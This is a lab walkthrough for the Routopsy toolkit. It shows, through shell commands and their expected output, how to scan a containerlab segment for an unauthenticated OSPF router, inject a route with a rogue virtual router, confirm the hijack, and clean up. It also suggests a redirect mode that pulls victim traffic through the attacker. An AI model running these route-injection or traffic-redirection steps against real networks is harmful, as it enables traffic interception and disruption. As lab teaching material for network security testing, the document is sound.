# OSPF attack walkthrough

Inject a route into an unauthenticated OSPF speaker using Routopsy's weaponised
virtual router.

## Topology

```
          host bridge: clabospf (10.10.10.254/24 on the host)
                 │
      ┌──────────┴───────────┐
      │                      │
   Routopsy              clab-routopsyospf-r1
 (on the host,            FRR, OSPF area 0
  sniffs clabospf)        eth1 = 10.10.10.1/24
```

`r1` runs plain OSPFv2 with no authentication and fast (1 s) hellos. The host
sits on the same segment via the `clabospf` bridge, so Routopsy can both see
r1's hellos and bring up its own OSPF router to peer with it.

## 1. Deploy

```bash
cd playground/containerlab/ospf
./deploy.sh
```

Confirm r1 is up and speaking OSPF:

```bash
sudo docker exec clab-routopsyospf-r1 vtysh -c "show ip ospf interface eth1"
# ... Area 0.0.0.0 ... State DR ...
```

## 2. Scan

From the toolkit directory, sniff the segment for vulnerable speakers:

```bash
cd ../../../routopsy-toolkit
sudo .venv/bin/python main.py --interface clabospf --protocol ospf --scan --count 3
```

Expected:

```
[-]Performing a scan on the following protocols: ['ospf']
[+]Detected a vulnerable OSPF configuration for 10.10.10.1
[+]Created OSPF configurations for 10.10.10.1 in /tmp/config
```

## 3. Attack — inject a route

Advertise `10.66.66.0/24` into the OSPF domain via a weaponised router that
peers with r1:

```bash
sudo .venv/bin/python main.py --interface clabospf --protocol ospf \
     --inject 10.66.66.0/24 --target 10.10.10.1
```

Routopsy generates the config, starts its `routopsy-frr` container, and it forms
an adjacency with r1.

## 4. Verify

On the victim, the adjacency is Full and the injected prefix is in its table:

```bash
sudo docker exec clab-routopsyospf-r1 vtysh -c "show ip ospf neighbor"
# Neighbor ID  ...  State            ...  Address
# 10.10.10.254 ...  Full/...         ...  10.10.10.254

sudo docker exec clab-routopsyospf-r1 vtysh -c "show ip route ospf"
# O>* 10.66.66.0/24 [110/0] via 10.10.10.254, eth1, ...
```

The `O>*` line is the injected route, now the victim's best path for
`10.66.66.0/24` via the attacker.

## 5. Clean up

```bash
# remove Routopsy's container, iptables rules and blackhole routes
sudo .venv/bin/python main.py --interface clabospf --protocol ospf --clean --target 10.10.10.1
# tear down the lab
cd ../playground/containerlab/ospf && ./destroy.sh
```

## Try next

- `--redirect <cidr>` instead of `--inject` to pull victim traffic for those
  prefixes through the attacker (sets up the DNAT/MASQUERADE path too).
- Raise `--count` if the scan returns before a hello arrives on a quiet segment.
